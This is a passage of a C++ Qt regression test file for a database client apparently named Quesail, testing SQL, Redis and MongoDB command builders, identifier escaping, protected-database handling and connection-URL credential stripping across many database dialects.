        const QStringList cols{QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("score")};
        const QStringList colTypes{QStringLiteral("bigint"), QStringLiteral("text"), QStringLiteral("integer")};
        const QVector<QVector<std::optional<QVariant>>> rows = {
            {QVariant::fromValue(1), QVariant(QStringLiteral("Alice")), QVariant::fromValue(95)},
            {std::nullopt, QVariant(QStringLiteral("Bob")), QVariant::fromValue(80)},
        };
        const QString sql = quesail::ui::formatGridRowsAsSqlUpdate(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("users"), cols, colTypes, rows,
            {QStringLiteral("id")});
        QVERIFY(sql.contains(QStringLiteral("UPDATE \"users\" SET \"name\" = 'Alice', \"score\" = 95 WHERE \"id\" = 1;")));
        QVERIFY(sql.contains(QStringLiteral("UPDATE \"users\" SET \"name\" = 'Bob', \"score\" = 80 WHERE \"id\" IS NULL;")));
    }

    // AV3: MongoDB modal editor preserves structured arrays/objects and valid $oid
    {
        const QString arrText = QStringLiteral("[{\"$oid\":\"507f1f77bcf86cd799439011\"},{\"tag\":\"vip\"}]");
        const auto parsed = quesail::parseMongoEditedCellValue(arrText, true);
        QVERIFY(parsed.valid);
        QVERIFY(parsed.isStructuredJson);
        QVERIFY(parsed.value.isArray());
        QCOMPARE(parsed.value.toArray().size(), 2);
        QCOMPARE(parsed.value.toArray().at(0).toObject().value(QStringLiteral("$oid")).toString(),
                 QStringLiteral("507f1f77bcf86cd799439011"));
    }

    // AV4: PostgreSQL ALTER SUBSCRIPTION splits REFRESH PUBLICATION out of transaction block
    {
        quesail::PostgresSubscriptionChanges ch;
        ch.subscriptionName = QStringLiteral("analytics_sub");
        ch.newOwner = QStringLiteral("repl_admin");
        ch.setPublications = {QStringLiteral("pub_orders")};
        ch.setOptions = {QStringLiteral("slot_name = 'analytics_slot'")};
        ch.refreshPublication = true;

        const auto plan = quesail::buildPostgresAlterSubscriptionPlan(ch);
        QVERIFY(plan.requiresAutocommitSplit);
        QCOMPARE(plan.transactionalStatements.size(), 3);
        QVERIFY(plan.transactionalStatements.at(0).contains(QStringLiteral("OWNER TO \"repl_admin\"")));
        QVERIFY(plan.transactionalStatements.at(1).contains(QStringLiteral("WITH (refresh = false)")));
        QCOMPARE(plan.autocommitStatements,
                 (QStringList{QStringLiteral("ALTER SUBSCRIPTION \"analytics_sub\" REFRESH PUBLICATION;")}));
    }

    // AV5: Batch DROP DATABASE skips protected system databases
    {
        const auto pgPlan = quesail::buildBatchDropDatabasesSql(
            quesail::DatabaseKind::PostgreSQL,
            {QStringLiteral("app_staging"), QStringLiteral("postgres"), QStringLiteral("template1"), QStringLiteral("qa_db")});
        QCOMPARE(pgPlan.dropStatements,
                 (QStringList{QStringLiteral("DROP DATABASE IF EXISTS \"app_staging\";"),
                              QStringLiteral("DROP DATABASE IF EXISTS \"qa_db\";")}));
        QCOMPARE(pgPlan.skippedSystemDatabases, (QStringList{QStringLiteral("postgres"), QStringLiteral("template1")}));
    }

    // AV6: Redis new-key command builder across types + TTL
    {
        quesail::RedisNewKeySpec sSpec;
        sSpec.key = QStringLiteral("session:101");
        sSpec.type = QStringLiteral("string");
        sSpec.value = QStringLiteral("active");
        sSpec.ttlSeconds = 60;
        const auto sPlan = quesail::buildRedisCreateKeyCommands(sSpec);
        QVERIFY(sPlan.valid);
        QCOMPARE(sPlan.commands.size(), 1);
        QCOMPARE(sPlan.commands.at(0),
                 (QStringList{QStringLiteral("SET"), QStringLiteral("session:101"),
                              QStringLiteral("active"), QStringLiteral("EX"), QStringLiteral("60")}));

        quesail::RedisNewKeySpec hSpec;
        hSpec.key = QStringLiteral("user:1");
        hSpec.type = QStringLiteral("hash");
        hSpec.field = QStringLiteral("role");
        hSpec.value = QStringLiteral("admin");
        hSpec.ttlSeconds = 120;
        const auto hPlan = quesail::buildRedisCreateKeyCommands(hSpec);
        QVERIFY(hPlan.valid);
        QCOMPARE(hPlan.commands.size(), 2);
        QCOMPARE(hPlan.commands.at(0),
                 (QStringList{QStringLiteral("HSET"), QStringLiteral("user:1"), QStringLiteral("role"), QStringLiteral("admin")}));
        QCOMPARE(hPlan.commands.at(1),
                 (QStringList{QStringLiteral("EXPIRE"), QStringLiteral("user:1"), QStringLiteral("120")}));
    }
}

void WorkbenchRegressionTest::testSprintAVBugFixesAndRegressions() {
    // Regression AV1: Dropping a SQL Server column without default constraint omits sys.default_constraints block
    {
        quesail::ConnectionProfile mssql;
        mssql.driver = quesail::DatabaseKind::SQLServer;
        quesail::TableDefinition before;
        before.exists = true;
        before.node.schema = QStringLiteral("dbo");
        before.node.object = QStringLiteral("orders");
        quesail::TableColumn cId, cNote;
        cId.originalName = cId.name = QStringLiteral("id");
        cId.type = QStringLiteral("int");
        cId.nullable = false;
        cId.primaryKey = 1;
        cNote.originalName = cNote.name = QStringLiteral("note");
        cNote.type = QStringLiteral("nvarchar(100)");
        before.columns = {cId, cNote};
        quesail::TableDefinition after = before;
        after.columns = {cId};
        const QStringList stmts = quesail::tableChangeSql(mssql, before, after);
        QCOMPARE(stmts, (QStringList{QStringLiteral("ALTER TABLE [dbo].[orders] DROP COLUMN [note]")}));
    }

    // Regression AV2: Empty selection returns empty; single column selection still builds valid UPDATE
    {
        QVERIFY(quesail::ui::formatGridRowsAsSqlUpdate(
                    quesail::DatabaseKind::MySQL, QStringLiteral("t"), {}, {}, {})
                    .isEmpty());
        const QString singleCol = quesail::ui::formatGridRowsAsSqlUpdate(
            quesail::DatabaseKind::MySQL, QStringLiteral("t"), {QStringLiteral("flag")},
            {QStringLiteral("int")}, {{QVariant::fromValue(1)}});
        QCOMPARE(singleCol, QStringLiteral("UPDATE `t` SET `flag` = 1 WHERE `flag` = 1;\n"));
    }

    // Regression AV3: Corrupted buffer ObjectId and malformed $oid are rejected
    {
        const auto bufErr = quesail::parseMongoEditedCellValue(
            QStringLiteral("[{\"buffer\":{\"0\":80,\"11\":17}}]"), true);
        QVERIFY(!bufErr.valid);
        QVERIFY(!bufErr.error.isEmpty());

        const auto oidErr = quesail::parseMongoEditedCellValue(
            QStringLiteral("{\"$oid\":\"not-hex\"}"), true);
        QVERIFY(!oidErr.valid);
    }

    // Regression AV4 & AV5: Refresh-only requires no split; batch drop deduplicates case-insensitively
    {
        quesail::PostgresSubscriptionChanges refreshOnly;
        refreshOnly.subscriptionName = QStringLiteral("sub_a");
        refreshOnly.refreshPublication = true;
        const auto plan = quesail::buildPostgresAlterSubscriptionPlan(refreshOnly);
        QVERIFY(!plan.requiresAutocommitSplit);
        QVERIFY(plan.transactionalStatements.isEmpty());
        QCOMPARE(plan.autocommitStatements.size(), 1);

        const auto dropDedup = quesail::buildBatchDropDatabasesSql(
            quesail::DatabaseKind::MySQL,
            {QStringLiteral("demo"), QStringLiteral("DEMO"), QStringLiteral("mysql"), QStringLiteral("sys")});
        QCOMPARE(dropDedup.dropStatements, (QStringList{QStringLiteral("DROP DATABASE IF EXISTS `demo`;")}));
        QCOMPARE(dropDedup.skippedSystemDatabases, (QStringList{QStringLiteral("mysql"), QStringLiteral("sys")}));
    }

    // Regression AV6: Empty Redis value rejected unless explicitly allowed; invalid hash/zset rejected
    {
        quesail::RedisNewKeySpec emptyVal;
        emptyVal.key = QStringLiteral("k1");
        emptyVal.type = QStringLiteral("string");
        emptyVal.value = QString();
        const auto rejected = quesail::buildRedisCreateKeyCommands(emptyVal);
        QVERIFY(!rejected.valid);
        QVERIFY(!rejected.error.isEmpty());

        emptyVal.allowEmptyValue = true;
        QVERIFY(quesail::buildRedisCreateKeyCommands(emptyVal).valid);

        quesail::RedisNewKeySpec badZset;
        badZset.key = QStringLiteral("z1");
        badZset.type = QStringLiteral("zset");
        badZset.value = QStringLiteral("m1");
        badZset.score = std::numeric_limits<double>::quiet_NaN();
        QVERIFY(!quesail::buildRedisCreateKeyCommands(badZset).valid);
    }
}

void WorkbenchRegressionTest::testSprintAWFeatures() {
    // AW1: Unique sanitized XML element names (ASCII + Unicode deduplication)
    {
        const QStringList asciiUnique = quesail::sanitizeUniqueXmlElementNames(
            {QStringLiteral("user name"), QStringLiteral("user/name"),
             QStringLiteral("姓名"), QStringLiteral("地址")},
            true);
        QCOMPARE(asciiUnique,
                 (QStringList{QStringLiteral("user_name"), QStringLiteral("user_name_2"),
                              QStringLiteral("column_3"), QStringLiteral("column_4")}));

        quesail::QueryResult res;
        res.columns = {QStringLiteral("a b"), QStringLiteral("a/b")};
        res.rows = {{QStringLiteral("x"), QStringLiteral("y")}};
        const QString xml = quesail::exportQueryResultAsXml(res);
        QVERIFY(xml.contains(QStringLiteral("<a_b>x</a_b>")));
        QVERIFY(xml.contains(QStringLiteral("<a_b_2>y</a_b_2>")));
    }

    // AW2: Redshift Serverless host detection & SYS_QUERY_HISTORY active queries SQL
    {
        QVERIFY(quesail::isRedshiftServerlessHost(
            QStringLiteral("workgroup.123456.us-east-1.redshift-serverless.amazonaws.com")));
        QVERIFY(!quesail::isRedshiftServerlessHost(
            QStringLiteral("cluster1.abc.us-east-1.redshift.amazonaws.com")));
        const QString serverlessSql = quesail::buildRedshiftActiveQueriesSql(true, 100);
        QVERIFY(serverlessSql.contains(QStringLiteral("FROM sys_query_history")));
        QVERIFY(serverlessSql.contains(QStringLiteral("LIMIT 100;")));
        const QString provSql = quesail::buildRedshiftActiveQueriesSql(false, 50);
        QVERIFY(provSql.contains(QStringLiteral("FROM stv_recents")));
    }

    // AW3: PostgreSQL WITH (...) storage options emitted even without autovacuum_enabled
    {
        const QString withClause = quesail::formatPostgresTableStorageOptionsClause({
            QStringLiteral("autovacuum_vacuum_threshold=100"),
            QStringLiteral("fillfactor=80"),
            QStringLiteral("toast.autovacuum_enabled=false"),
        });
        QCOMPARE(withClause,
                 QStringLiteral("WITH (autovacuum_vacuum_threshold = 100, fillfactor = 80, toast.autovacuum_enabled = false)"));
    }

    // AW4: PostgreSQL partitioned table row & size aggregation via pg_partition_tree
    {
        const QString statsSql = quesail::buildPostgresPartitionedTableStatsSql(
            QStringLiteral("analytics"), QStringLiteral("events"));
        QVERIFY(statsSql.contains(QStringLiteral("pg_catalog.pg_partition_tree(parent.oid)")));
        QVERIFY(statsSql.contains(QStringLiteral("GREATEST(child.reltuples, 0)")));
        QVERIFY(statsSql.contains(QStringLiteral("pg_catalog.pg_total_relation_size(child.oid)")));
        QVERIFY(statsSql.contains(QStringLiteral("n.nspname = 'analytics' AND parent.relname = 'events'")));
    }

    // AW5: MySQL 9.x native VECTOR(N) type validation
    {
        const auto vecExplicit = quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(1536)"), 9);
        QVERIFY(vecExplicit.isVectorType);
        QVERIFY(vecExplicit.valid);
        QCOMPARE(vecExplicit.dimensions, 1536);
        QCOMPARE(vecExplicit.normalizedType, QStringLiteral("VECTOR(1536)"));

        const auto vecDefault = quesail::inspectMysqlVectorColumnType(QStringLiteral("vector"), 9);
        QVERIFY(vecDefault.isVectorType);
        QVERIFY(vecDefault.valid);
        QCOMPARE(vecDefault.dimensions, 2048);
        QCOMPARE(vecDefault.normalizedType, QStringLiteral("VECTOR(2048)"));
    }

    // AW6a: Doris SHOW CREATE TABLE index extraction
    {
        const QString dorisDdl = QStringLiteral(
            "CREATE TABLE `logs` (\n"
            "  `id` BIGINT,\n"
            "  `msg` TEXT,\n"
            "  `uid` BIGINT,\n"
            "  INDEX idx_msg (`msg`) USING INVERTED PROPERTIES(\"parser\" = \"english\") COMMENT 'fulltext idx',\n"
            "  INDEX idx_uid (`uid`) USING BITMAP\n"
            ") ENGINE=OLAP;");
        const auto idxList = quesail::parseDorisShowCreateTableIndexes(dorisDdl);
        QCOMPARE(idxList.size(), 2);
        QCOMPARE(idxList.at(0).name, QStringLiteral("idx_msg"));
        QCOMPARE(idxList.at(0).columns, (QStringList{QStringLiteral("msg")}));
        QCOMPARE(idxList.at(0).indexType, QStringLiteral("INVERTED"));
        QCOMPARE(idxList.at(0).comment, QStringLiteral("fulltext idx"));
        QCOMPARE(idxList.at(1).name, QStringLiteral("idx_uid"));
        QCOMPARE(idxList.at(1).indexType, QStringLiteral("BITMAP"));
    }

    // AW6b: PostgreSQL COPY ... (mapped columns) FROM STDIN SQL builder
    {
        const QString copySql = quesail::buildPostgresCopyFromStdinSql(
            QStringLiteral("public"), QStringLiteral("orders"),
            {QStringLiteral("id"), QStringLiteral("amount")}, true, true, QLatin1Char(','));
        QCOMPARE(copySql,
                 QStringLiteral("COPY \"public\".\"orders\" (\"id\", \"amount\") FROM STDIN WITH (FORMAT csv, HEADER true, DELIMITER ',');"));
    }
}

void WorkbenchRegressionTest::testSprintAWBugFixesAndRegressions() {
    // Regression AW1: Leading xml/digit names stay valid XML & unique
    {
        const QStringList tags = quesail::sanitizeUniqueXmlElementNames(
            {QStringLiteral("xml_id"), QStringLiteral("xml id"), QStringLiteral("123")}, true);
        QCOMPARE(tags, (QStringList{QStringLiteral("_xml_id"), QStringLiteral("_xml_id_2"), QStringLiteral("_123")}));
    }

    // Regression AW3: Invalid reloptions keys ignored; duplicate keys overwrite cleanly
    {
        QVERIFY(quesail::formatPostgresTableStorageOptionsClause({QStringLiteral("bad key=1"), QStringLiteral("noequals")}).isEmpty());
        const QString deduped = quesail::formatPostgresTableStorageOptionsClause(
            {QStringLiteral("fillfactor=70"), QStringLiteral("fillfactor=90")});
        QCOMPARE(deduped, QStringLiteral("WITH (fillfactor = 90)"));
    }

    // Regression AW4: Empty PG schema/table returns empty; single quotes escaped
    {
        QVERIFY(quesail::buildPostgresPartitionedTableStatsSql(QString(), QStringLiteral("t")).isEmpty());
        const QString quoted = quesail::buildPostgresPartitionedTableStatsSql(
            QStringLiteral("s'1"), QStringLiteral("t'2"));
        QVERIFY(quoted.contains(QStringLiteral("s''1")));
        QVERIFY(quoted.contains(QStringLiteral("t''2")));
    }

    // Regression AW5: Invalid MySQL VECTOR dimensions & MySQL < 9 version errors; non-VECTOR ignored
    {
        QVERIFY(!quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(0)"), 9).valid);
        QVERIFY(!quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(20000)"), 9).valid);
        QVERIFY(!quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(abc)"), 9).valid);
        const auto v8 = quesail::inspectMysqlVectorColumnType(QStringLiteral("VECTOR(512)"), 8);
        QVERIFY(v8.isVectorType);
        QVERIFY(!v8.valid);
        QVERIFY(!v8.error.isEmpty());
        QVERIFY(!quesail::inspectMysqlVectorColumnType(QStringLiteral("VARCHAR(255)"), 9).isVectorType);
    }

    // Regression AW6b: Empty PG copy table returns empty; tab delimiter escaped as E'\t'
    {
        QVERIFY(quesail::buildPostgresCopyFromStdinSql(
                    QStringLiteral("public"), QString(), {QStringLiteral("id")})
                    .isEmpty());
        const QString tsvCopy = quesail::buildPostgresCopyFromStdinSql(
            QString(), QStringLiteral("events"), {}, false, false, QLatin1Char('\t'));
        QCOMPARE(tsvCopy,
                 QStringLiteral("COPY \"events\" FROM STDIN WITH (FORMAT text, DELIMITER E'\\t');"));
    }
}

void WorkbenchRegressionTest::testSprintAXFeatures() {
    // AX1: MySQL functional index expression formatting + regular key formatting
    {
        QCOMPARE(quesail::formatMysqlIndexKeyPart(
                     quesail::DatabaseKind::MySQL, QStringLiteral("email"), {}, 64, QStringLiteral("D")),
                 QStringLiteral("`email`(64) DESC"));
        QCOMPARE(quesail::formatMysqlIndexKeyPart(
                     quesail::DatabaseKind::MySQL, {}, QStringLiteral("lower(`email`)"), {}, QStringLiteral("D")),
                 QStringLiteral("(lower(`email`)) DESC"));
    }

    // AX2: Merge consecutive single-table ALTER TABLE statements for supported dialects
    {
        const QStringList mysqlAlters{
            QStringLiteral("ALTER TABLE `users` ADD COLUMN `age` INT;"),
            QStringLiteral("ALTER TABLE `users` ADD COLUMN `bio` TEXT;"),
            QStringLiteral("ALTER TABLE `users` MODIFY COLUMN `name` VARCHAR(120);"),
            QStringLiteral("CREATE INDEX `idx_age` ON `users` (`age`);"),
            QStringLiteral("ALTER TABLE `users` DROP COLUMN `legacy`;"),
        };
        const QStringList merged = quesail::mergeSingleTableAlterStatements(
            quesail::DatabaseKind::MySQL, mysqlAlters);
        QCOMPARE(merged.size(), 3);
        QVERIFY(merged.at(0).startsWith(QStringLiteral("ALTER TABLE `users`")));
        QVERIFY(merged.at(0).contains(QStringLiteral("ADD COLUMN `age` INT,\n")));
        QVERIFY(merged.at(0).contains(QStringLiteral("MODIFY COLUMN `name` VARCHAR(120);")));
        QCOMPARE(merged.at(1), QStringLiteral("CREATE INDEX `idx_age` ON `users` (`age`);"));
        QCOMPARE(merged.at(2), QStringLiteral("ALTER TABLE `users` DROP COLUMN `legacy`;"));

        // Unsupported dialects (e.g. SQLite / SQLServer) stay unmerged
        const QStringList sqliteStmts{
            QStringLiteral("ALTER TABLE \"t\" ADD COLUMN a INT;"),
            QStringLiteral("ALTER TABLE \"t\" ADD COLUMN b INT;"),
        };
        QCOMPARE(quesail::mergeSingleTableAlterStatements(quesail::DatabaseKind::SQLite, sqliteStmts),
                 sqliteStmts);
    }

    // AX3: Safe PostgreSQL UPDATE ... FROM generator (keyed & keyless)
    {
        const auto keyed = quesail::buildPostgresUpdateFromSql(
            QStringLiteral("public"), QStringLiteral("users"), QStringLiteral("users_stage"),
            {QStringLiteral("id"), QStringLiteral("name"), QStringLiteral("score")},
            {QStringLiteral("id")});
        QVERIFY(keyed.hasExplicitKey);
        QVERIFY(keyed.warning.isEmpty());
        QCOMPARE(keyed.sql,
                 QStringLiteral("UPDATE \"public\".\"users\" AS t\n"
                                "SET \"name\" = s.\"name\", \"score\" = s.\"score\"\n"
                                "FROM \"public\".\"users_stage\" AS s\n"
                                "WHERE t.\"id\" = s.\"id\";"));

        const auto keyless = quesail::buildPostgresUpdateFromSql(
            QStringLiteral("public"), QStringLiteral("logs"), QStringLiteral("logs_stage"),
            {QStringLiteral("ts"), QStringLiteral("msg")});
        QVERIFY(!keyless.hasExplicitKey);
        QVERIFY(!keyless.warning.isEmpty());
        QVERIFY(!keyless.sql.contains(QStringLiteral("srcON")));
        QVERIFY(keyless.sql.contains(QStringLiteral("WHERE /* TODO: specify join condition */ t.\"ts\" = s.\"ts\";")));
    }

    // AX4: PostgreSQL database & schema size catalog SQL
    {
        const QString dbSizes = quesail::buildPostgresDatabaseSizesSql(false);
        QVERIFY(dbSizes.contains(QStringLiteral("pg_catalog.pg_database_size(d.oid)")));
        QVERIFY(dbSizes.contains(QStringLiteral("WHERE NOT d.datistemplate")));

        const QString schemaSizes = quesail::buildPostgresSchemaSizesSql(true);
        QVERIFY(schemaSizes.contains(QStringLiteral("pg_catalog.pg_total_relation_size(c.oid)")));
        QVERIFY(schemaSizes.contains(QStringLiteral("n.nspname NOT IN ('pg_catalog', 'information_schema')")));
    }

    // AX5: ClickHouse join_use_nulls = 0 catalog safety guard
    {
        QCOMPARE(quesail::ensureClickHouseCatalogSafeSettings(
                     QStringLiteral("SELECT name, type FROM system.columns FORMAT JSONEachRow;")),
                 QStringLiteral("SELECT name, type FROM system.columns SETTINGS join_use_nulls = 0 FORMAT JSONEachRow;"));
        QCOMPARE(quesail::ensureClickHouseCatalogSafeSettings(
                     QStringLiteral("SELECT name FROM system.tables SETTINGS max_threads = 2;")),
                 QStringLiteral("SELECT name FROM system.tables SETTINGS max_threads = 2, join_use_nulls = 0;"));
    }

    // AX6: Dialect-specific client application name connection properties
    {
        QCOMPARE(quesail::clientApplicationNameProperty(quesail::DatabaseKind::MySQL),
                 qMakePair(QStringLiteral("program_name"), QStringLiteral("Quesail")));
        QCOMPARE(quesail::clientApplicationNameProperty(quesail::DatabaseKind::PostgreSQL),
                 qMakePair(QStringLiteral("application_name"), QStringLiteral("Quesail")));
        QCOMPARE(quesail::clientApplicationNameProperty(quesail::DatabaseKind::SQLServer),
                 qMakePair(QStringLiteral("Application Name"), QStringLiteral("Quesail")));
        QCOMPARE(quesail::clientApplicationNameProperty(quesail::DatabaseKind::Oracle),
                 qMakePair(QStringLiteral("v$session.program"), QStringLiteral("Quesail")));
    }
}

void WorkbenchRegressionTest::testSprintAXBugFixesAndRegressions() {
    // Regression AX1: Already-parenthesized expression not double-wrapped; empty returns empty
    {
        QCOMPARE(quesail::formatMysqlIndexKeyPart(
                     quesail::DatabaseKind::MySQL, {}, QStringLiteral("(lower(`email`))")),
                 QStringLiteral("(lower(`email`))"));
        QVERIFY(quesail::formatMysqlIndexKeyPart(quesail::DatabaseKind::MySQL, {}, {}).isEmpty());
    }

    // Regression AX2: Different tables are never merged across consecutive ALTER TABLE statements
    {
        const QStringList diffTables{
            QStringLiteral("ALTER TABLE `t1` ADD COLUMN a INT;"),
            QStringLiteral("ALTER TABLE `t2` ADD COLUMN b INT;"),
        };
        QCOMPARE(quesail::mergeSingleTableAlterStatements(quesail::DatabaseKind::MySQL, diffTables),
                 diffTables);
    }

    // Regression AX3 & AX5: Empty PG UPDATE FROM rejected; idempotent join_use_nulls = 0 untouched
    {
        QVERIFY(quesail::buildPostgresUpdateFromSql(
                    QString(), QString(), QStringLiteral("src"), {QStringLiteral("a")})
                    .sql.isEmpty());
        const QString alreadySafe = QStringLiteral("SELECT * FROM system.tables SETTINGS join_use_nulls = 0;");
        QCOMPARE(quesail::ensureClickHouseCatalogSafeSettings(alreadySafe), alreadySafe);
    }

    // Regression AX6: Application name strips injection chars and truncates at 63 chars
    {
        const QString dirty(QStringLiteral("My;App\nName") + QString(80, QLatin1Char('Z')));
        const auto prop = quesail::clientApplicationNameProperty(quesail::DatabaseKind::PostgreSQL, dirty);
        QCOMPARE(prop.first, QStringLiteral("application_name"));
        QCOMPARE(prop.second.size(), 63);
        QVERIFY(!prop.second.contains(QLatin1Char(';')));
        QVERIFY(!prop.second.contains(QLatin1Char('\n')));
    }
}

void WorkbenchRegressionTest::testSprintAYFeatures() {
    // AY1: MySQL DELIMITER $$ / fallback delimiter routine wrapper
    {
        const QString wrapped = quesail::wrapMysqlRoutineWithDelimiter(
            QStringLiteral("CREATE PROCEDURE p() BEGIN SELECT 1; END;"));
        QCOMPARE(wrapped,
                 QStringLiteral("DELIMITER $$\nCREATE PROCEDURE p() BEGIN SELECT 1; END$$\nDELIMITER ;"));

        const QString hasDollar = quesail::wrapMysqlRoutineWithDelimiter(
            QStringLiteral("CREATE PROCEDURE p() BEGIN SELECT '$$'; END;"));
        QVERIFY(hasDollar.startsWith(QStringLiteral("DELIMITER //\n")));
        QVERIFY(hasDollar.endsWith(QStringLiteral("END//\nDELIMITER ;")));
    }

    // AY2: Sorted MySQL privileges with 8.0 dynamic privilege descriptions
    {
        const auto privs = quesail::describeAndSortMysqlPrivileges({
            QStringLiteral("select"),
            QStringLiteral("BACKUP_ADMIN"),
            QStringLiteral("SYSTEM_USER"),
            QStringLiteral("SELECT"),
            QStringLiteral("ALTER"),
        });
        QCOMPARE(privs.size(), 4);
        QCOMPARE(privs.at(0).name, QStringLiteral("ALTER"));
        QVERIFY(!privs.at(0).dynamicPrivilege);
        QCOMPARE(privs.at(1).name, QStringLiteral("BACKUP_ADMIN"));
        QVERIFY(privs.at(1).dynamicPrivilege);
        QVERIFY(!privs.at(1).description.isEmpty());
        QCOMPARE(privs.at(2).name, QStringLiteral("SELECT"));
        QVERIFY(!privs.at(2).dynamicPrivilege);
        QCOMPARE(privs.at(3).name, QStringLiteral("SYSTEM_USER"));
        QVERIFY(privs.at(3).dynamicPrivilege);
    }

    // AY3: PostgreSQL 19+ COPY ... TO STDOUT (FORMAT json, FORCE_ARRAY true)
    {
        const auto plan = quesail::buildPostgresCopyToJsonSql(
            QStringLiteral("public"), QStringLiteral("events"), 19, true,
            {QStringLiteral("id"), QStringLiteral("payload")});
        QVERIFY(plan.supported);
        QCOMPARE(plan.sql,
                 QStringLiteral("COPY \"public\".\"events\" (\"id\", \"payload\") TO STDOUT WITH (FORMAT json, FORCE_ARRAY true);"));
    }

    // AY4: PostgreSQL schema rename DDL builder
    {
        const auto pgRename = quesail::buildRenameSchemaSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("legacy"), QStringLiteral("archive"));
        QVERIFY(pgRename.supported);
        QCOMPARE(pgRename.sql, QStringLiteral("ALTER SCHEMA \"legacy\" RENAME TO \"archive\";"));
    }

    // AY5: Dameng partitioned & sub-partitioned table metadata query
    {
        const QString sql = quesail::damengTablePartitionsMetadataSql(
            QStringLiteral("SALES"), QStringLiteral("ORDERS"), true);
        QVERIFY(sql.contains(QStringLiteral("FROM ALL_TAB_PARTITIONS p")));
        QVERIFY(sql.contains(QStringLiteral("LEFT JOIN ALL_TAB_SUBPARTITIONS sp")));
        QVERIFY(sql.contains(QStringLiteral("p.TABLE_OWNER = 'SALES' AND p.TABLE_NAME = 'ORDERS'")));
    }

    // AY6a & AY6b: Extract CREATE TABLE target & batch table structure refresh planner
    {
        const auto created = quesail::extractCreatedTableFromDdl(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("/* init */\nCREATE TABLE IF NOT EXISTS \"analytics\".\"daily_stats\" (id INT);"));
        QVERIFY(created.has_value());
        QCOMPARE(created->schema, QStringLiteral("analytics"));
        QCOMPARE(created->table, QStringLiteral("daily_stats"));

        const auto tempTbl = quesail::extractCreatedTableFromDdl(
            quesail::DatabaseKind::PostgreSQL,
            QStringLiteral("CREATE TEMP TABLE tmp_users (id INT);"));
        QVERIFY(tempTbl.has_value());
        QVERIFY(tempTbl->schema.isEmpty());
        QCOMPARE(tempTbl->table, QStringLiteral("tmp_users"));

        QStringList manyTables;
        for (int i = 0; i < 120; ++i)
            manyTables << QStringLiteral("tbl_%1").arg(i);
        manyTables << QStringLiteral("TBL_0"); // duplicate case-insensitive
        const auto refresh = quesail::planBatchTableStructureRefresh(manyTables, 50, 2000);
        QCOMPARE(refresh.normalizedTables.size(), 120);
        QCOMPARE(refresh.batchCount, 3);
        QVERIFY(!refresh.truncated);
    }
}

void WorkbenchRegressionTest::testSprintAYBugFixesAndRegressions() {
    // Regression AY1: Already-delimited or empty DDL stays intact
    {
        const QString delimited = QStringLiteral("DELIMITER //\nCREATE PROCEDURE p() BEGIN SELECT 1; END//");
        QCOMPARE(quesail::wrapMysqlRoutineWithDelimiter(delimited), delimited);
        QVERIFY(quesail::wrapMysqlRoutineWithDelimiter(QString()).isEmpty());
    }

    // Regression AY3 & AY4: PG < 19 rejected for COPY JSON; protected schemas / MySQL rejected for ALTER SCHEMA
    {
        const auto pg18 = quesail::buildPostgresCopyToJsonSql(QStringLiteral("public"), QStringLiteral("t"), 18);
        QVERIFY(!pg18.supported);
        QVERIFY(!pg18.error.isEmpty());

        QVERIFY(!quesail::buildRenameSchemaSql(quesail::DatabaseKind::PostgreSQL,
                                               QStringLiteral("public"), QStringLiteral("public2"))
                     .supported);
        QVERIFY(!quesail::buildRenameSchemaSql(quesail::DatabaseKind::PostgreSQL,
                                               QStringLiteral("pg_catalog"), QStringLiteral("sys2"))
                     .supported);
        QVERIFY(!quesail::buildRenameSchemaSql(quesail::DatabaseKind::MySQL,
                                               QStringLiteral("old_db"), QStringLiteral("new_db"))
                     .supported);
    }

    // Regression AY5: Empty Dameng owner/table returns empty; includeSubpartitions=false skips join
    {
        QVERIFY(quesail::damengTablePartitionsMetadataSql(QString(), QStringLiteral("T")).isEmpty());
        const QString partOnly = quesail::damengTablePartitionsMetadataSql(
            QStringLiteral("HR"), QStringLiteral("EMP"), false);
        QVERIFY(partOnly.contains(QStringLiteral("FROM ALL_TAB_PARTITIONS p")));
        QVERIFY(!partOnly.contains(QStringLiteral("ALL_TAB_SUBPARTITIONS")));
    }

    // Regression AY6a & AY6b: Non-table CREATE returns nullopt; refresh caps at maxTables cleanly
    {
        QVERIFY(!quesail::extractCreatedTableFromDdl(
                     quesail::DatabaseKind::PostgreSQL, QStringLiteral("CREATE VIEW v_a AS SELECT 1;"))
                     .has_value());
        const auto capped = quesail::planBatchTableStructureRefresh(
            {QStringLiteral("t1"), QStringLiteral("t2"), QStringLiteral("t3"),
             QStringLiteral("t4"), QStringLiteral("t5"), QStringLiteral("t6")},
            2, 5);
        QVERIFY(capped.truncated);
        QCOMPARE(capped.normalizedTables.size(), 5);
        QCOMPARE(capped.batchCount, 3);
    }
}

void WorkbenchRegressionTest::testSprintAZFeatures() {
    // AZ1: PostgreSQL URL-based multi-DB re-scoping strips credentials cleanly
    {
        QString err;
        const QString rewritten = quesail::rewritePostgresUrlDatabase(
            QStringLiteral("jdbc:postgresql://alice:secret@db.internal:5433/default_db?sslmode=require"),
            QStringLiteral("analytics"), &err);
        QVERIFY(err.isEmpty());
        QCOMPARE(rewritten,
                 QStringLiteral("jdbc:postgresql://alice@db.internal:5433/analytics?sslmode=require"));
        QVERIFY(!rewritten.contains(QStringLiteral("secret")));

        const QString nativeRewritten = quesail::rewritePostgresUrlDatabase(
            QStringLiteral("postgresql://db.internal:5432/postgres"), QStringLiteral("sales"));
        QCOMPARE(nativeRewritten, QStringLiteral("postgresql://db.internal:5432/sales"));
    }

    // AZ2: Kafka message fuzzy search & max result bounding
    {
        const QVector<quesail::KafkaMessageRecord> msgs{
            {0, 10, 1000, QStringLiteral("order-1"), QStringLiteral("created")},
            {0, 11, 2000, QStringLiteral("user-2"), QStringLiteral("order paid")},
            {1, 12, 3000, QStringLiteral("audit-3"), QStringLiteral("noop")},
            {1, 13, 4000, QStringLiteral("ORDER-4"), QStringLiteral("shipped")},
        };
        quesail::KafkaMessageFilterOptions opts;
        opts.query = QStringLiteral("order");
        opts.maxResults = 2;
        const auto res = quesail::filterKafkaMessages(msgs, opts);
        QVERIFY(res.truncated);
        QCOMPARE(res.matches.size(), 2);
        QCOMPARE(res.matches.at(0).offset, 10);
